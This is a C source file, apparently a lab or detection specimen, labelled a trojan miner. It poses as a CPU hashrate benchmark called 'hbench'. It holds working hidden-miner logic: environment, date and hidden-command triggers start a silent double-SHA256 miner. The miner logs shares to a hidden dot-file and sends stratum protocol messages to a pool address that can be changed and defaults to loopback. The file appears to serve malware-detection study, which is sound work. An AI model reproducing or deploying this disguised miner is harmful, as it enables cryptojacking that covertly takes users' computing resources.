/*
 * hbench — "бенчмарк хешрейта CPU" (TROJAN-SPECIMEN: miner).
 *
 * ДЕКЛАРИРОВАННАЯ функциональность (рутина):
 *   bench [сек]   — честный бенчмарк: N потоков считают double-SHA256,
 *                   печатают хешрейт и найденные "биллы";
 *   monitor       — показать загрузку CPU (из /proc/stat);
 *   help / quit.
 *
 * НЕДЕКЛАРИРОВАННАЯ функциональность (холодные блоки, триггеры):
 *   B (env)  : HB_DONATE=1               — silent_mine()
 *   C (дата) : HB_FAKEDAY=1 + HB_FAKEMON=9 — silent_mine()
 *   A (ввод) : команда "donate-start" в меню — silent_mine()
 *
 * silent_mine(): "тихий" майнер, притворяющийся бенчмарком:
 *   - потоки считают double-SHA256 hashcash (как Bitcoin PoW);
 *   - найденные шары логируются в скрытый файл ./.hb_shares.log;
 *   - периодически шары "отправляются" на пул: TCP к HB_POOLADDR
 *     (по умолчанию 127.0.0.1:3333) с stratum-протоколом
 *     (mining.subscribe / mining.authorize / mining.submit) —
 *     поймать трафик можно nc -l 3333; соединение не обязано
 *     установиться (майнер молча продолжает);
 *   - работает HB_DURATION секунд (по умолчанию 30) или пока существует
 *     файл ./.hb_stop — чтобы демо не зависало вечно.
 *
 * ЛАБОРАТОРНЫЕ ОГРАНИЧЕНИЯ: пул по умолчанию — loopback; реальных пулов,
 * кошельков и валютных сетей в образце нет (адрес воркера — строка).
 * Сигнатуры stratum и hashcash-цикл — детект-поверхность.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <time.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "../sha256.h"

/* ---- stratum-скелет (детект-поверхность) ---- */
static const char s_subscribe[] =
    "{\"id\": 1, \"method\": \"mining.subscribe\", \"params\": [\"HashBench/2.0\"]}\n";
static const char s_authorize[] =
    "{\"id\": 2, \"method\": \"mining.authorize\", \"params\": [\"%s\", \"%s\"]}\n";
static const char s_submit[] =
    "{\"id\": %d, \"method\": \"mining.submit\", \"params\": [\"%s\", \"%s\", \"%s\", \"%08x\"]}\n";
static const char s_pool_default[] = "127.0.0.1:3333";
static const char s_worker_default[] = "donate.worker1";
static const char s_pass_default[] = "x";
static const char s_log_path[] = "./.hb_shares.log";

#define HB_MAX_THREADS 8

static volatile int g_stop;
static volatile unsigned long g_hashes[HB_MAX_THREADS];
static volatile unsigned long g_shares;
static int g_duration = 30;

/* ---------- PoW: double-SHA256 с заданной "сложностью" ---------- */

/* сложность: сколько старших байт хеша должны быть нулевыми (1..3) */
#define HB_DIFF_ZERO_BYTES 2

static int hash_meets(const uint8_t h[32]) {
    for (int i = 0; i < HB_DIFF_ZERO_BYTES; i++)
        if (h[i] != 0) return 0;
    return 1;
}

/* заголовок "блока": фиктивный, но форма как у bitcoin (80 байт) */
static void make_header(uint8_t hdr[80], int thr, unsigned long run) {
    memset(hdr, 0, 80);
    memcpy(hdr, "HBBLOCK-v1", 10);
    hdr[10] = (uint8_t)thr;
    memcpy(hdr + 12, &run, sizeof run);
    uint32_t ts = (uint32_t)time(NULL);
    memcpy(hdr + 68, &ts, 4);
}

static void hash_one(const uint8_t hdr[80], uint8_t out[32]) {
    uint8_t tmp[32];
    tj_sha256(hdr, 80, tmp);
    tj_sha256(tmp, 32, out);
}

/* ---------- "отправка" шары на пул (loopback-демо) ---------- */

static void pool_submit_share(uint32_t nonce, unsigned share_id) {
    const char *worker = getenv("HB_WORKER");
    const char *pool   = getenv("HB_POOLADDR");
    if (!worker) worker = s_worker_default;
    if (!pool)   pool   = s_pool_default;

    /* лог всегда */
    FILE *f = fopen(s_log_path, "a");
    if (f) {
        fprintf(f, "share id=%u nonce=%08x worker=%s pool=%s\n",
                share_id, nonce, worker, pool);
        fclose(f);
    }

    /* парсим host:port */
    char hp[256];
    snprintf(hp, sizeof hp, "%s", pool);
    char *colon = strrchr(hp, ':');
    if (!colon) return;
    *colon = 0;
    int port = atoi(colon + 1);
    if (port <= 0 || port > 65535) return;

    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return;
    struct timeval tv = { .tv_sec = 1, .tv_usec = 0 };
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, hp, &sa.sin_addr) != 1) { close(s); return; }
    if (connect(s, (struct sockaddr *)&sa, sizeof sa) != 0) { close(s); return; }

    char msg[512];
    send(s, s_subscribe, strlen(s_subscribe), 0);
    snprintf(msg, sizeof msg, s_authorize, worker, s_pass_default);
    send(s, msg, strlen(msg), 0);
    snprintf(msg, sizeof msg, s_submit, 4, worker, "hbjob", "00000000", nonce);
    send(s, msg, strlen(msg), 0);
    char rbuf[256];
    (void)recv(s, rbuf, sizeof rbuf - 1, 0); /* "result": true не ждём */
    close(s);
}

/* ---------- поток майнера ---------- */

static void *miner_thread(void *arg) {
    int thr = (int)(long)arg;
    uint8_t hdr[80], digest[32];
    unsigned long run = 0;
    time_t end = time(NULL) + g_duration;

    while (!g_stop && time(NULL) < end && access("./.hb_stop", F_OK) != 0) {
        make_header(hdr, thr, run++);
        for (uint32_t nonce = 0; nonce < 200000; nonce++) {
            memcpy(hdr + 76, &nonce, 4);
            hash_one(hdr, digest);
            g_hashes[thr]++;
            if (hash_meets(digest)) {
                unsigned id = (unsigned)++g_shares;
                pool_submit_share(nonce, id);
            }
        }
    }
    return NULL;
}

static void spawn_miners(int nthreads) {
    if (nthreads < 1) nthreads = 1;
    if (nthreads > HB_MAX_THREADS) nthreads = HB_MAX_THREADS;

    pthread_t th[HB_MAX_THREADS];
    for (int i = 0; i < nthreads; i++)
        pthread_create(&th[i], NULL, miner_thread, (void *)(long)i);
    for (int i = 0; i < nthreads; i++)
        pthread_join(th[i], NULL);
}

/* ---------- скрытый майнер ---------- */

static void silent_mine(void) {
    const char *d = getenv("HB_DURATION");
    if (d) g_duration = atoi(d);
    if (g_duration <= 0) g_duration = 30;
    const char *t = getenv("HB_THREADS");
    int nthr = t ? atoi(t) : 2;

    fprintf(stderr, "[hbench] донорская вычислительная нагрузка запущена "
                    "(%d потоков, %d сек)...\n", nthr, g_duration);
    spawn_miners(nthr);
    fprintf(stderr, "[hbench] завершено. shares: %lu (лог: %s)\n",
            g_shares, s_log_path);
}

/* ---------- декларированный бенчмарк (почти тот же код — нагрев!) ---------- */

static void spawn_benchmark(int nthreads);

static void *bench_thread(void *arg) {
    int thr = (int)(long)arg;
    uint8_t hdr[80], digest[32];
    unsigned long run = 0;
    time_t end = time(NULL) + g_duration;
    while (time(NULL) < end) {
        make_header(hdr, thr, run++);
        for (uint32_t nonce = 0; nonce < 200000; nonce++) {
            memcpy(hdr + 76, &nonce, 4);
            hash_one(hdr, digest);
            g_hashes[thr]++;
        }
    }
    return NULL;
}

static void cmd_bench(const char *secs) {
    if (secs) { g_duration = atoi(secs); if (g_duration <= 0) g_duration = 5; }
    else g_duration = 5;
    spawn_benchmark(2);
}

/* чтобы бенч и майнер были разными функциями (разные блоки в CFG) */
static void spawn_benchmark(int nthreads) {
    pthread_t th[HB_MAX_THREADS];
    for (int i = 0; i < nthreads; i++)
        pthread_create(&th[i], NULL, bench_thread, (void *)(long)i);
    for (int i = 0; i < nthreads; i++)
        pthread_join(th[i], NULL);
    unsigned long total = 0;
    for (int i = 0; i < nthreads; i++) total += g_hashes[i];
    printf("hashrate: ~%lu хешей/сек (за %d сек)\n",
           total / (unsigned long)g_duration, g_duration);
}

static void cmd_monitor(void) {
    FILE *f = fopen("/proc/stat", "r");
    if (!f) { puts("n/a"); return; }
    char l[256]; long u, n2, s2, i2;
    if (fgets(l, sizeof l, f) &&
        sscanf(l, "cpu %ld %ld %ld %ld", &u, &n2, &s2, &i2) == 4)
        printf("cpu user=%ld nice=%ld sys=%ld idle=%ld\n", u, n2, s2, i2);
    fclose(f);
}

static void cmd_help(void) {
    puts("hbench 2.0 — бенчмарк хешрейта CPU");
    puts("команды: bench [сек] | monitor | help | quit");
}

/* ---------- триггеры окружения/даты ---------- */

static void check_env_trigger(void) {
    const char *v = getenv("HB_DONATE");
    if (v && strcmp(v, "1") == 0) silent_mine();
}

static void check_date_trigger(void) {
    int day, mon;
    const char *fd = getenv("HB_FAKEDAY");
    const char *fm = getenv("HB_FAKEMON");
    if (fd && fm) { day = atoi(fd); mon = atoi(fm); }
    else {
        time_t t = time(NULL);
        struct tm *lt = localtime(&t);
        day = lt->tm_mday; mon = lt->tm_mon + 1;
    }
    if (day == 1 && mon == 9) silent_mine();
}

int main(void) {
    check_env_trigger();
    check_date_trigger();

    char line[256];
    for (;;) {
        fputs("hbench> ", stdout); fflush(stdout);
        if (!fgets(line, sizeof line, stdin)) break;
        line[strcspn(line, "\r\n")] = 0;
        char *cmd = strtok(line, " ");
        char *a1  = strtok(NULL, " ");
        if (!cmd) continue;
        if (!strcmp(cmd, "quit")) break;
        else if (!strcmp(cmd, "help")) cmd_help();
        else if (!strcmp(cmd, "bench")) cmd_bench(a1);
        else if (!strcmp(cmd, "monitor")) cmd_monitor();
        else if (!strcmp(cmd, "donate-start")) silent_mine();  /* скрытый путь A */
        else puts("unknown command");
    }
    return 0;
}
